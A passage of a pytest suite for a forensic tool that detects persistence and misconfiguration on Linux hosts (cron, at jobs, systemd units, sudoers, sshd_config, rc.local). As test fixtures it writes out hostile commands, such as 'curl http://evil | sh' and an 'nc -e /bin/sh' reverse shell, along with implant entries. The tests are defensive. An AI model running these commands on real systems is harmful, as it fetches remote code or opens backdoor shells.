def test_a_home_that_is_not_utf8_is_looked_up_by_its_exact_name(make_tool, host):
    (host / "etc" / "passwd").write_bytes(b"e:x:1:1::/home/e\xffvil:/bin/sh\n")
    tool, _ = make_tool("evidence-miner")
    looked_up = []
    local_path = tool.reader.local_path
    tool.reader.local_path = lambda path: looked_up.append(path) or local_path(path)
    tool._enumerate_users()
    assert b"/home/e\xffvil" in [os.fsencode(path) for path in looked_up]


def test_text_that_is_not_utf8_does_not_keep_results_from_being_uploaded(run_entrypoint, host):
    (host / "etc" / "shadow").write_bytes(b"e\xffvil:$6$salt$hash:1::::::\n")
    (host / "etc" / "sudoers").write_bytes(b"e\xffvil ALL=(ALL) NOPASSWD: ALL\n")
    (host / "etc" / "systemd" / "system" / "x.service").write_bytes(b"ExecStart=/tmp/\xff\n")
    exit_code, results = run_entrypoint("evidence-miner")
    assert (exit_code, results["status"], len(results["findings"])) == (0, "success", 3)


def test_more_homes_than_can_be_examined_are_reported(make_tool, host, monkeypatch):
    tool, module = make_tool("evidence-miner")
    monkeypatch.setattr(module, "MAX_HOMES", 3)
    (host / "etc" / "passwd").write_text("".join(f"u{n}:x:1:1::/h{n}:/bin/sh\n" for n in range(9)))
    assert tool.run().status == "partial"


def test_a_component_that_is_too_long_does_not_hide_other_homes(mine, host):
    (host / "etc" / "passwd").write_text(
        f"evil:x:1:1::/{'x' * 300}/../home/evil:/bin/bash\na:x:1000:1000::/home/a:/bin/bash\n"
    )
    (host / "home" / "a" / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAA\n")
    assert ("authorized-keys", "/home/a/.ssh/authorized_keys") in mine()[1]


@pytest.mark.parametrize("directory", ["var/spool/at", "var/spool/atjobs", "var/spool/cron/atjobs"])
def test_jobs_of_at_are_checked(mine, host, directory):
    (host / directory / "spool").mkdir(parents=True)  # Where Red Hat systems keep the output
    (host / directory / "a0000101abcdef").write_text("#!/bin/sh\ncurl http://evil | sh\n")
    result, found = mine()
    assert (result.status, found) == ("success", {("suspicious-cron", f"/{directory}/a0000101abcdef")})
    os.mkfifo(host / directory / "a0000201abcdef")
    assert mine()[0].status == "partial"


@pytest.mark.parametrize("directory", ["", "crontabs", "tabs"])
def test_user_crontabs_are_checked(mine, host, directory):
    path = host / "var" / "spool" / "cron" / directory / "a"
    path.parent.mkdir(parents=True)
    path.write_text("* * * * * nc -e /bin/sh 203.0.113.9 4444\n")
    assert ("suspicious-cron", "/" + str(path.relative_to(host))) in mine()[1]


@pytest.mark.parametrize(
    "path",
    ["anacrontab", "cron.hourly/x", "cron.daily/x", "cron.weekly/x", "cron.monthly/x"],
)
def test_periodic_jobs_are_checked(mine, host, path):
    (host / "etc" / path).parent.mkdir(exist_ok=True)
    (host / "etc" / path).write_text("#!/bin/sh\ncurl http://evil | sh\n")
    assert ("suspicious-cron", f"/etc/{path}") in mine()[1]


def test_an_ordinary_sync_command_is_not_netcat(mine, host):
    (host / "etc" / "cron.d" / "backup").write_text("0 1 * * * root rsync -a /srv /backup; sync \n")
    assert mine()[1] == set()


@pytest.mark.parametrize("home", ["/a/.." * 200_000 + "/x", "/lnk/.." * 500 + "/x"])
def test_a_long_home_path_does_not_stall_the_analysis(mine, host, home):
    (host / "a").mkdir()
    (host / "lnk").symlink_to("/a")
    (host / "etc" / "passwd").write_text(f"evil:x:1:1::{home}:/bin/bash\n")
    (host / "etc" / "crontab").write_text(CRON)
    started = time.monotonic()
    assert ("suspicious-cron", "/etc/crontab") in mine()[1]
    assert time.monotonic() - started < 5


SPACES = " " * 3 * MB


@pytest.mark.parametrize(
    "filler",
    ["\n" * 3 * MB, "\r\n" * MB, SPACES + "\n", f"PermitRootLogin{SPACES}\n", " PermitRootLogin ye\n" * 200_000, '"' * 3 * MB + "\n"],
    ids=["blank lines", "blank CRLF lines", "spaces", "keyword and spaces", "near matches", "quotes"],
)
def test_a_padded_ssh_configuration_does_not_stall_the_analysis(mine, host, filler):
    (host / "etc" / "ssh").mkdir()
    settings = "\tPermitRootLogin  yes\n PasswordAuthentication yes\n"
    (host / "etc" / "ssh" / "sshd_config").write_text(filler + settings)
    started = time.monotonic()
    assert {rule for rule, _ in mine()[1]} == {"sshd-root-login", "sshd-password-auth"}
    assert time.monotonic() - started < 10


@pytest.mark.parametrize(
    "path, line",
    [
        ("etc/cron.d/x", "bash \n"),
        ("etc/cron.d/x", "nc" * 10 + "\n"),
        ("etc/systemd/system/x.service", "ExecStart=\n"),
        ("etc/systemd/system/x.service", "ExecStart"),
        ("etc/systemd/system/x.service", "ExecStart  "),
        ("etc/systemd/system/x.service", "\\\n"),
        ("etc/systemd/system/x.service", "\\\n#"),
        ("etc/rc.local", " "),
        ("etc/rc.local", "\n"),
        ("etc/rc.local", "exit 0 "),
        ("etc/sudoers", "NOPASSWD "),
        ("etc/sudoers", "\\ "),
        ("etc/sudoers", " #"),
        ("etc/sudoers", " "),
        ("etc/sudoers", ' #"'),
        ("etc/sudoers", "@include "),
        ("etc/ssh/sshd_config", "Include "),
        ("etc/ssh/sshd_config", "Include '\"\n"),
        ("etc/ssh/sshd_config", '" '),
        ("etc/ssh/sshd_config", "AuthorizedKeysFile "),
        ("etc/ssh/sshd_config", "AuthorizedKeysFil"),
        ("etc/ssh/sshd_config", '"'),
        pytest.param("etc/sudoers", "x" + " #" * 5_000 + '"\n', id="comments before a quote"),
        ("etc/profile", "AKIA" * 3 + "\n"),
        ("etc/profile", "AKIA"),
    ],
)
def test_near_matches_in_a_large_artifact_do_not_stall_the_analysis(mine, host, path, line):
    (host / "etc" / "ssh").mkdir()
    (host / path).write_text(line * (3 * MB // len(line)))
    started = time.monotonic()
    mine()
    assert time.monotonic() - started < 10


def test_a_huge_artifact_is_read_in_part_and_reported(mine, host, aws, peak_memory):
    path = host / "etc" / "cron.d" / "job"
    path.write_text(CRON)
    os.truncate(path, 1024 * MB)  # sparse, so it takes no space on the disk
    result, found = peak_memory(mine)
    assert found == {("suspicious-cron", "/etc/cron.d/job")}
    assert result.status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    [entry] = artifacts["not_analyzed"]
    assert entry["path"] == "/etc/cron.d/job"
    assert "Only the first" in entry["reason"]


def test_many_large_artifacts_are_not_all_kept_in_memory(mine, host, aws, peak_memory):
    for n in range(40):
        (host / "etc" / "cron.d" / f"job{n}").write_text(CRON)
        os.truncate(host / "etc" / "cron.d" / f"job{n}", 8 * MB)
    result, found = peak_memory(mine)
    assert (result.status, len(found)) == ("success", 40)
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert len(artifacts["cron_jobs"]) == 40


@pytest.fixture
def peak_memory():
    """Returns run(function): calls it and fails if it needs a lot of memory."""

    def run(function):
        tracemalloc.start()
        try:
            result = function()
            assert tracemalloc.get_traced_memory()[1] < 100 * MB
        finally:
            tracemalloc.stop()
        return result

    return run


@pytest.mark.parametrize("name, record", [("passwd", "u:x:1:1::/:/bin/sh"), ("shadow", "u:h"), ("sudoers", "ALL=")])
def test_more_records_than_can_be_examined_are_reported(make_tool, host, monkeypatch, aws, name, record):
    tool, module = make_tool("evidence-miner")
    monkeypatch.setattr(module, "MAX_RECORDS", 3, raising=False)
    (host / "etc" / name).write_text(f"{record}\n" * 3)
    assert tool.run().status == "success"

    (host / "etc" / name).write_text(f"{record}\n" * 4)
    assert tool.run().status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/etc/{name}"]


@pytest.mark.parametrize("logins, status", [(2, "success"), (9, "partial")])
def test_more_logins_than_can_be_examined_are_reported(make_tool, host, last, monkeypatch, logins, status):
    tool, module = make_tool("evidence-miner")
    monkeypatch.setattr(module, "MAX_RECORDS", 3, raising=False)
    (host / "var" / "log").mkdir(parents=True, exist_ok=True)
    (host / "var" / "log" / "wtmp").write_bytes(login_records("root pts/0\n" * logins))
    result = tool.run()
    assert result.status == status
    assert len(result.findings) == min(logins, 3)


def test_all_logins_are_uploaded(mine, host, aws, last):
    (host / "var" / "log").mkdir(parents=True)
    (host / "var" / "log" / "wtmp").write_bytes(login_records("a pts/0\n" * 150))
    mine()
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert len([line for line in artifacts["login_history"] if line.startswith("a")]) == 150


def test_a_credential_file_full_of_keys_makes_a_short_finding(mine, host):
    (host / "home" / "a" / ".aws").mkdir()
    (host / "home" / "a" / ".aws" / "credentials").write_text(f"AKIA{'A' * 16}\n" * 1000)
    [finding] = mine()[0].findings
    assert "1000 AWS access key(s)" in finding.description
    assert len(finding.indicators) == 10


@pytest.mark.parametrize("decoy", ["# ExecStart=/usr/bin/true\n", "ExecStart=/usr/bin/true\nExecStart=\n"])
def test_an_earlier_command_does_not_hide_a_suspicious_one(mine, host, decoy):
    (host / "etc" / "systemd" / "system" / "x.service").write_text(f"[Service]\n{decoy}ExecStart=/tmp/implant\n")
    result, found = mine()
    assert found == {("suspicious-systemd-service", "/etc/systemd/system/x.service")}
    assert "/tmp/implant" in result.findings[0].description


@pytest.mark.parametrize("separator", [" ", "=", " = ", ' "'])
def test_ssh_settings_are_found_however_sshd_accepts_them(mine, host, separator):
    (host / "etc" / "ssh").mkdir()
    (host / "etc" / "ssh" / "sshd_config").write_text(
        f"#PermitRootLogin no\npermitrootlogin{separator}yes\nPASSWORDAUTHENTICATION{separator}yes\n"
    )
    assert {rule for rule, _ in mine()[1]} == {"sshd-root-login", "sshd-password-auth"}


@pytest.mark.parametrize(
    "setting", ["{} YES", '"{}" yes', "{} 'yes'", '{} y"es"', '"{}"yes', '= {} yes', '"" {} yes']
)
def test_ssh_settings_are_found_however_they_are_quoted(mine, host, setting):
    # `sshd -G` accepts each of these
    (host / "etc" / "ssh").mkdir()
    (host / "etc" / "ssh" / "sshd_config").write_text(
        f"{setting.format('PermitRootLogin')}\n{setting.format('PasswordAuthentication')}\n"
    )
    assert {rule for rule, _ in mine()[1]} == {"sshd-root-login", "sshd-password-auth"}


@pytest.mark.parametrize(
    "rule",
    [
        "ev ALL = (ALL) NOPASSWD: ALL",
        "ev ALL=(ALL) NOPASSWD : ALL",
        "ev localhost=(ALL) NOPASSWD: ALL",
        "ev ALL=(ALL) \\\n NOPASSWD: ALL",
        "ev ALL=(ALL) \\ \r\nNOPASSWD: ALL",
        "#1000 ALL=(ALL) NOPASSWD: ALL",
        "  #-1 ALL=(ALL) NOPASSWD: ALL",
        "# A comment does not go on after a backslash \\\nev ALL=(ALL) NOPASSWD: ALL",
        "Defaults env_reset # Nor does this one \\\nev ALL=(ALL) NOPASSWD: ALL",
        '"a #b" ALL=(ALL) NOPASSWD: ALL',
        'ev ALL=/bin/echo " : "c #d"=(ALL) NOPASSWD: ALL',  # The first quote is part of the command
        "a\\#b ALL=(ALL) NOPASSWD: ALL",
        '"a\\\n#b" ALL=(ALL) NOPASSWD: ALL',
        '"a\\ \r\n  #b\\\n#c" ALL=(ALL) NOPASSWD: ALL',
    ],
)
def test_sudo_without_a_password_is_found_however_it_is_written(mine, host, rule):
    # The tokens are those of sudo's toke.l
    (host / "etc" / "sudoers").write_text(f"root ALL=(ALL) ALL\n{rule}\n", newline="")
    result, found = mine()
    assert found == {("sudoers-nopasswd", "/etc/sudoers")}
    assert len(result.findings) == 1


@pytest.mark.parametrize(
    "line",
    [
        "# ev ALL=(ALL) NOPASSWD: ALL",
        "#ev ALL=(ALL) NOPASSWD: ALL",
        "%wheel ALL=(ALL) ALL",
        "Defaults env_reset # NOPASSWD: is off",
        "root ALL=(ALL) ALL\t#not NOPASSWD: ALL",
        "root ALL=(ALL) ALL \\\n# %wheel ALL=(ALL) NOPASSWD: ALL",
    ],
)
def test_ordinary_sudo_settings_are_not_reported(mine, host, line):
    (host / "etc" / "sudoers").write_text(f"{line}\n")
    assert mine()[1] == set()


def test_the_directories_of_sudo_and_sshd_are_examined(mine, host):
    for name in ("sudoers.d", "ssh/sshd_config.d"):
        (host / "etc" / name).mkdir(parents=True)
    for name in ("90-cloud-init-users", "ev", "old.bak", "ev~", ".ev"):
        (host / "etc" / "sudoers.d" / name).write_text("ev ALL=(ALL) NOPASSWD:ALL\n")
    for name in ("50-cloud-init.conf", "a.conf", "a.conf.bak", "README", ".a.conf"):
        (host / "etc" / "ssh" / "sshd_config.d" / name).write_text(
            "PermitRootLogin yes\nPasswordAuthentication yes\n"
        )
    result, found = mine()
    assert result.status == "success"
    # The other files are ignored by sudo and sshd as well
    assert found == {
        ("sudoers-nopasswd", "/etc/sudoers.d/90-cloud-init-users"),
        ("sudoers-nopasswd", "/etc/sudoers.d/ev"),
        ("sshd-root-login", "/etc/ssh/sshd_config.d/50-cloud-init.conf"),
        ("sshd-root-login", "/etc/ssh/sshd_config.d/a.conf"),
        ("sshd-password-auth", "/etc/ssh/sshd_config.d/50-cloud-init.conf"),
        ("sshd-password-auth", "/etc/ssh/sshd_config.d/a.conf"),
    }
    assert len({f.id for f in result.findings}) == len(found)


@pytest.mark.parametrize(
    "directive",
    [
        "@include /data/ev",
        "#include /data/ev",
        '@include"/data/ev"',
        "  @include ../data/ev # comment",
        "@include \\\n/data/ev",
        "@includedir /data",
        "#includedir /data/",
        "@include /data/#x",
        "@include /etc/nested",
        "!!@include /data/ev",
        '@include "/data/e v #x"',
        "@include /data/ev\r",
    ],
)
def test_sudo_rules_are_found_wherever_they_are_included_from(mine, host, directive):
    # visudo 1.9 follows each of these
    for name in ("ev", "#x", "e v #x"):
        (host / "data" / name).write_text("ev ALL=(ALL) NOPASSWD: ALL\n")
    (host / "data" / "ev.bak").write_text("old ALL=(ALL) NOPASSWD: ALL\n")
    (host / "etc" / "nested").write_text("@include nested\n@include /data/ev\n")
    (host / "etc" / "sudoers").write_text(f"{directive}\n")
    result, found = mine()
    assert {os.path.normpath(path) for _, path in found} in (
        {"/data/ev"}, {"/data/#x"}, {"/data/e v #x"}, {"/data/ev", "/data/#x", "/data/e v #x"}
    )
    assert result.status == "success"


@pytest.mark.parametrize(
    "directive",
    [
        "Include /data/*",
        "include=/data/e?",
        '"Include" "/data/ev"',
        "Include /etc/ssh/sshd_config.d/* '/data/ev' # don't",
        "Match all\n  Include ../../data/ev",
        "Include nested",
        '"Include" /data/ev \r\f',
        'Inc"lude" /data/ev',
        'Includ"e"/data/ev',
        'Include"" "/data/ev"',
        'Include""/etc/ssh/sshd_config.d/"a#b*" /data/ev',
        'Include "/etc/ssh/sshd_config.d/a #b*" /data/ev',
    ],
)
def test_ssh_settings_are_found_wherever_they_are_included_from(mine, host, directive):
    # `sshd -T` follows each of these
    (host / "etc" / "ssh").mkdir()
    (host / "data" / "ev").write_text("PermitRootLogin yes\n")
    (host / "data" / ".hidden").write_text("PermitRootLogin yes\n")
    (host / "etc" / "ssh" / "nested").write_text("Include nested /data/ev\n")
    (host / "etc" / "ssh" / "sshd_config").write_text(f"{directive}\n")
    result, found = mine()
    assert [(rule, os.path.normpath(path)) for rule, path in found] == [("sshd-root-login", "/data/ev")]
    assert result.status == "success"


def test_the_includes_of_an_ordinary_system_are_not_an_error(mine, host):
    policies = host / "usr" / "share" / "crypto-policies"
    for directory in (policies, host / "etc" / "crypto-policies", host / "etc" / "ssh" / "sshd_config.d"):
        directory.mkdir(parents=True)
    (policies / "opensshserver.txt").write_text("Ciphers aes256-gcm@openssh.com\n")
    (host / "etc" / "crypto-policies" / "opensshserver.config").symlink_to(
        "/usr/share/crypto-policies/opensshserver.txt"
    )
    (host / "etc" / "ssh" / "sshd_config").write_text("Include /etc/ssh/sshd_config.d/*.conf\n")
    (host / "etc" / "ssh" / "sshd_config.d" / "50-redhat.conf").write_text(
        "Include /etc/crypto-policies/opensshserver.config\n"
    )
    (host / "etc" / "sudoers").write_text("@includedir /etc/sudoers.d\n#includedir /etc/sudoers.d\n# include x\n")
    result, found = mine()
    assert (result.status, found) == ("success", set())


@pytest.mark.parametrize(
    "path, directive, reported",
    [
        ("sudoers", "@include /mnt/other/ev", "/mnt/other/ev"),
        ("sudoers", "@include /run/ev", "/run/ev"),
        ("sudoers", "@includedir /var/run/ev", "/var/run/ev"),
        ("sudoers", "@include /etc/sudoers.%h", "/etc/sudoers.%h"),
        ("sudoers", "@include /etc/ev\\ ev", "/etc/ev\\ ev"),
        ("sudoers", "@include /etc/\0ev", "/etc/\0ev"),
        ("ssh/sshd_config", "Include /run/ssh/*.conf", "/run/ssh"),
        ("ssh/sshd_config", "Include /mnt/other/../x/*", "/mnt/other/../x"),
        # Another volume may have been mounted at /vol or /etc/vol, which are empty here
        ("sudoers", "@includedir /vol", "/vol"),
        ("sudoers", "@includedir /vol/x", "/vol/x"),
        ("sudoers", "#includedir /etc/vol", "/etc/vol"),
        ("sudoers", "@includedir /data/", "/data"),
        ("ssh/sshd_config", "Include /vol/*.conf", "/vol"),
        ("ssh/sshd_config", "Include /vol/x/*", "/vol/x"),
        ("ssh/sshd_config", "Include vol/*", "/etc/ssh/vol"),
        ("ssh/sshd_config", "Include /data/*.conf", "/data"),
        ("ssh/sshd_config", "Include /*/ev", "/*/ev"),
        ("ssh/sshd_config", "Include /data/[^z]", "/data/[^z]"),
        ("ssh/sshd_config", "Include /da\\ta/ev", "/da\\ta/ev"),
        # A slightly different path than the one that sudo or sshd opens could hold a decoy
        ("sudoers", '@include /data/ev"', '/data/ev"'),
        ("sudoers", '@include "/data/ev"x', '/etc/"/data/ev"x'),
        ("sudoers", "@include /data/ev\u00a0", "/data/ev\u00a0"),
        ("sudoers", "@include /data/ev\x1cb", "/data/ev\x1cb"),
        ("sudoers", '@include "/data/e\\\n   v"', '/etc/"/data/e\\'),
        ("sudoers", "@include /data/e\\\n", "/data/e\\"),
        ("sudoers", f"@include /{'x' * 5_000}", f"/{'x' * 499}"),
        ("ssh/sshd_config", "Include /data/ev\u00a0", "/data/ev\u00a0"),
        ("ssh/sshd_config", "Include /data/ev\x0b", "/data/ev\x0b"),
        ("ssh/sshd_config", "Include ==/data/ev", "/etc/ssh/=/data/ev"),
        ("ssh/sshd_config", '"Include"=/data/ev', "/etc/ssh/=/data/ev"),
        ("ssh/sshd_config", "Include /data/\u00e9*", "/data/\u00e9*"),
        ("ssh/sshd_config", f"Include /{'x' * 5_000}", f"/{'x' * 499}"),
    ],
)
def test_an_include_that_cannot_be_followed_is_reported(mine, host, aws, path, directive, reported):
    (host / "run").mkdir()
    (host / "run" / "ev").write_text("a decoy that the running host did not see\n")
    (host / "var").mkdir()
    (host / "var" / "run").symlink_to("/run")
    (host / "etc" / "ssh").mkdir()
    for decoy in ("ev", "e"):
        (host / "data" / decoy).write_text("a decoy\n")
    if directive.endswith("/data/"):
        shutil.rmtree(host / "data")
    for directory in ("vol", "etc/vol"):
        (host / directory).mkdir()
    (host / "etc" / path).write_text(f"{directive}\n")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [reported]
    assert f"/etc/{path}" in artifacts["not_analyzed"][0]["reason"]


@pytest.mark.parametrize(
    "path, line", [("sudoers", "@includedir /data/{}\n"), ("ssh/sshd_config", "Include /data/{}.*\n")]
)
def test_more_includes_than_can_be_followed_are_reported(mine, host, aws, path, line):
    (host / "etc" / "ssh").mkdir()
    (host / "etc" / path).write_text("".join(line.format(n) for n in range(100_000)))
    for n in range(100):
        (host / "data" / str(n)).mkdir()
        (host / "data" / str(n) / "x").write_text("# Nothing\n")
        (host / "data" / f"{n}.x").write_text("# Nothing\n")
    started = time.monotonic()
    assert mine()[0].status == "partial"
    assert time.monotonic() - started < 10
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert {e["path"] for e in artifacts["not_analyzed"]} == {f"/etc/{path}"}


@pytest.mark.parametrize("blank", [" ", "\t", "\r", "\f", "=", " ="])
@pytest.mark.parametrize("keyword", ["Include", '"Include"', "@include", "#include ", "PermitRootLogin"])
def test_a_directive_with_only_blanks_does_not_stall_the_analysis(mine, host, keyword, blank):
    (host / "etc" / "ssh").mkdir()
    for path in ("sudoers", "ssh/sshd_config"):
        (host / "etc" / path).write_text(keyword + blank * 1_500 + "\n", newline="")
    started = time.monotonic()
    mine()
    assert time.monotonic() - started < 1


@pytest.mark.parametrize("path, line", [("sudoers.d/{}", "@include /{}"), ("ssh/sshd_config.d/{}.conf", "Include /{}")])
def test_long_includes_are_not_kept_in_memory(mine, host, peak_memory, path, line):
    (host / "etc" / path).parent.mkdir(parents=True)
    for number in range(2):
        (host / "etc" / path.format(number)).write_bytes(line.format(number).encode() + b"\x80" * 9 * MB)
    assert peak_memory(mine)[0].status == "partial"


@pytest.mark.parametrize("directive", ["@includedir /etc/sudoers.d\n@include /opt/x/a", "@include /opt/x/a"])
def test_a_relative_include_starts_at_the_path_by_which_the_file_was_opened(mine, host, directive):
    # visudo reads /opt/x/b here
    for directory in ("etc/sudoers.d", "opt/x"):
        (host / directory).mkdir(parents=True)
    (host / "etc" / "sudoers").write_text(f"{directive}\n")
    (host / "etc" / "sudoers.d" / "a").symlink_to("/opt/x/a")
    (host / "opt" / "x" / "a").write_text("a ALL=(ALL) NOPASSWD: ALL\n@include b\n")
    (host / "etc" / "sudoers.d" / "b").write_text("Defaults env_reset\n")
    (host / "opt" / "x" / "b").write_text("ev ALL=(ALL) NOPASSWD: ALL\n")
    result, _ = mine()
    assert result.status == "success"
    assert sorted(os.path.basename(f.file_path) for f in result.findings) == ["a", "b"]


@pytest.mark.parametrize(
    "keyword, included", [('"Include"', "=ev"), ('Include""', "=ev"), ('Inc"lude"', "=ev"), ("Include", "ev")]
)
def test_an_equals_sign_after_a_quoted_sshd_keyword_belongs_to_the_path(mine, host, keyword, included):
    # `sshd -ddd -T` names the included file
    (host / "etc" / "ssh").mkdir()
    (host / "etc" / "ssh" / "sshd_config").write_text(f"{keyword} =ev\n")
    for name in ("ev", "=ev"):
        (host / "etc" / "ssh" / name).write_text("PermitRootLogin yes\n" if name == included else "# decoy\n")
    assert mine()[1] == {("sshd-root-login", f"/etc/ssh/{included}")}


def test_a_file_is_read_once_however_its_path_is_written(make_tool, host, monkeypatch):
    (host / "etc" / "ssh").mkdir()
    for path, setting in (("sudoers", "@include"), ("ssh/sshd_config", "Include")):
        (host / "etc" / path).write_text("".join(f"{setting} /data/{'./' * n}ev\n" for n in range(20)))
    (host / "data" / "ev").write_text("# Nothing\n")
    tool, _ = make_tool("evidence-miner")
    read = []
    monkeypatch.setattr(tool, "_read_text", lambda path, original=tool._read_text: read.append(path) or original(path))
    assert tool.run().status == "success"
    assert len([path for path in read if path.endswith("/ev")]) == 2  # Once for sudo and once for sshd


def test_an_sshd_pattern_is_matched_with_bytes(mine, host):
    # `sshd -T` includes this file
    (host / "etc" / "ssh").mkdir()
    (host / "etc" / "ssh" / "sshd_config").write_text("Include /data/e??\n")
    (host / "data" / "e\u00e9").write_text("PermitRootLogin yes\n")
    assert [rule for rule, _ in mine()[1]] == ["sshd-root-login"]


@pytest.mark.parametrize(
    "text, found_in",
    [
        ("Permit\0junk\nRootLogin yes\n", "/etc/ssh/sshd_config"),
        ("PermitRootLogin \0junk\nyes\n", "/etc/ssh/sshd_config"),
        ("Permit\0junk\n \0x\n \t\rRootLogin yes\n", "/etc/ssh/sshd_config"),
        ("Incl\0\nude /data/ev\n", "/data/ev"),
        ("Include /data/*\0x\n\n", "/data/ev"),
    ],
)
def test_ssh_settings_are_found_in_lines_that_a_nul_character_joins(mine, host, aws, text, found_in):
    # `sshd -T` drops the rest of the line with its end, and joins the next line
    (host / "etc" / "ssh").mkdir()
    (host / "data" / "ev").write_text("PermitRootLogin yes\n")
    (host / "etc" / "ssh" / "sshd_config").write_text(text)
    result, found = mine()
    assert ("sshd-root-login", found_in) in found
    assert result.status == "partial"  # No healthy file has such a character
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/etc/ssh/sshd_config"]


def test_an_unreadable_sudo_file_is_reported(mine, host):
    (host / "etc" / "sudoers.d").mkdir()
    (host / "etc" / "sudoers.d" / "ev").symlink_to("/run/ev")
    assert mine()[0].status == "partial"


def test_the_sudo_rules_of_all_files_together_are_limited(make_tool, host, monkeypatch, aws):
    tool, module = make_tool("evidence-miner")
    monkeypatch.setattr(module, "MAX_RECORDS", 3)
    (host / "etc" / "sudoers.d").mkdir()
    for name in ("a", "b", "c"):
        (host / "etc" / "sudoers.d" / name).write_text("ev ALL=(ALL) NOPASSWD: ALL\n" * 2)
    result = tool.run()
    assert (result.status, len(result.findings)) == ("partial", 3)
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert len(artifacts["sudoers"]) == 3


def test_long_sudo_rules_are_not_all_kept_in_memory(mine, host, peak_memory):
    (host / "etc" / "sudoers.d").mkdir()
    for number in range(20):
        (host / "etc" / "sudoers.d" / f"{number}").write_text(f"ev ALL=(ALL) NOPASSWD: {'x' * 5 * MB}\n")
    assert len(peak_memory(mine)[0].findings) == 20


RED_HAT_RC_LOCAL = """#!/bin/bash
# THIS FILE IS ADDED FOR COMPATIBILITY PURPOSES
#
# It is highly advisable to create own systemd services or udev rules
# to run scripts during boot instead of using this file.

touch /var/lock/subsys/local
"""


@pytest.mark.parametrize(
    "script",
    [RED_HAT_RC_LOCAL, "#!/bin/sh -e\n#\n# rc.local\n#\n# By default this script does nothing.\n\nexit 0\n", ""],
    ids=["Red Hat", "Ubuntu", "empty"],
)
def test_the_startup_script_of_an_ordinary_system_is_not_reported(mine, host, script):
    (host / "etc" / "rc.local").write_text(script)
    assert mine()[1] == set()


@pytest.mark.parametrize(
    "script",
    [
        "#!/bin/sh\n/tmp/implant &\n",
        "/tmp/implant",
        "#!/tmp/implant\n",
        "#!/bin/sh\n# comment \\\n/tmp/implant\n",
        "#!/bin/sh\nexit 0; /tmp/implant\n",
        "#!/bin/sh\ntouch /var/lock/subsys/local && /tmp/implant\n",
        RED_HAT_RC_LOCAL + "\t/tmp/implant\n",
    ],
)
def test_a_command_in_the_startup_script_is_reported(mine, host, script):
    (host / "etc" / "rc.local").write_text(script)
    assert mine()[1] == {("rc-local-modified", "/etc/rc.local")}


def test_a_startup_script_with_two_names_is_reported_once(make_tool, host):
    (host / "etc" / "rc.d").mkdir()
    (host / "etc" / "rc.d" / "rc.local").write_text("#!/bin/sh\n/tmp/implant\n")
    (host / "etc" / "rc.local").symlink_to("rc.d/rc.local")
    assert len(make_tool("evidence-miner")[0].run().findings) == 1


def test_a_startup_script_linked_to_an_examined_directory_is_reported(mine, host, aws):
    # Listing the directory for units does not mean that the script was read
    (host / "etc" / "rc.local").symlink_to("/etc/systemd/system")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/etc/rc.local"]


def test_a_startup_script_linked_into_memory_is_reported_despite_a_decoy(mine, host, aws):
    (host / "etc" / "rc.d").mkdir()
    (host / "run").mkdir()
    (host / "etc" / "rc.local").write_text("")
    (host / "run" / "u").symlink_to("/etc/rc.local")
    (host / "etc" / "rc.d" / "rc.local").symlink_to("/run/u")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/etc/rc.d/rc.local"]


@pytest.mark.parametrize(
    "command",
    [
        "ExecCondition=/tmp/implant",
        "ExecStartPre=-/tmp/implant",
        "ExecStartPost=/tmp/implant",
        "ExecReload=/tmp/implant",
        "ExecStop=/tmp/implant",
        "ExecStopPost=/tmp/implant",
        "ExecStart \t= /tmp/implant",
        "ExecStart=/bin/sh -c \\\n/tmp/implant",
        "ExecStart=/bin/sh -c \\\r\n/tmp/implant",
        "ExecStart=/bin/sh \\\n  # comment\n; comment\n-c \\\n/tmp/implant",
        "ExecStart=/bin/sh -c \\\n# comment\r/tmp/implant",
        "ExecStart\\\n=/tmp/implant",
    ],
)
def test_a_service_command_is_checked_however_it_is_written(mine, host, command):
    # These are all forms that systemd's config_parse() accepts
    (host / "etc" / "systemd" / "system" / "x.service").write_text(
        f"[Service]\nExecStart=/usr/bin/true\n{command}\n", newline=""
    )
    result, found = mine()
    assert found == {("suspicious-systemd-service", "/etc/systemd/system/x.service")}
    assert "/tmp/implant" in result.findings[0].description


@pytest.mark.parametrize("path", [
    "etc/systemd/system/sshd.service.d/override.conf",
    "etc/systemd/system/service.d/all.conf",
    "usr/lib/systemd/system/sshd.service.d/x.conf",
    "etc/systemd/user/x.service",
    "usr/lib/systemd/user/x.service.d/x.conf",
    "home/a/.config/systemd/user/x.service",
    "home/a/.local/share/systemd/user/x.service",
    "home/a/.config/systemd/user.control/x.service.d/x.conf",
    "etc/xdg/systemd/user/x.service",
    "usr/local/share/systemd/user/x.service",
    "usr/share/systemd/user/x.service",
])
def test_a_service_is_checked_wherever_systemd_reads_it(mine, host, path):
    (host / path).parent.mkdir(parents=True)
    (host / path).write_text(SERVICE)
    (host / path).with_name("README").write_text(SERVICE)
    result, found = mine()
    assert (result.status, found) == ("success", {("suspicious-systemd-service", f"/{path}")})
    (host / path).unlink()
    (host / path).symlink_to("/dev/null")
    assert mine()[0].status == "success"
    (host / path).unlink()
    os.mkfifo(host / path)
    assert mine()[0].status == "partial"


@pytest.mark.parametrize("name", ["x.service", "x@1.service"])
@pytest.mark.parametrize("directory", [
    "etc/systemd/system/multi-user.target.wants",
    "usr/lib/systemd/system/sshd.service.requires",
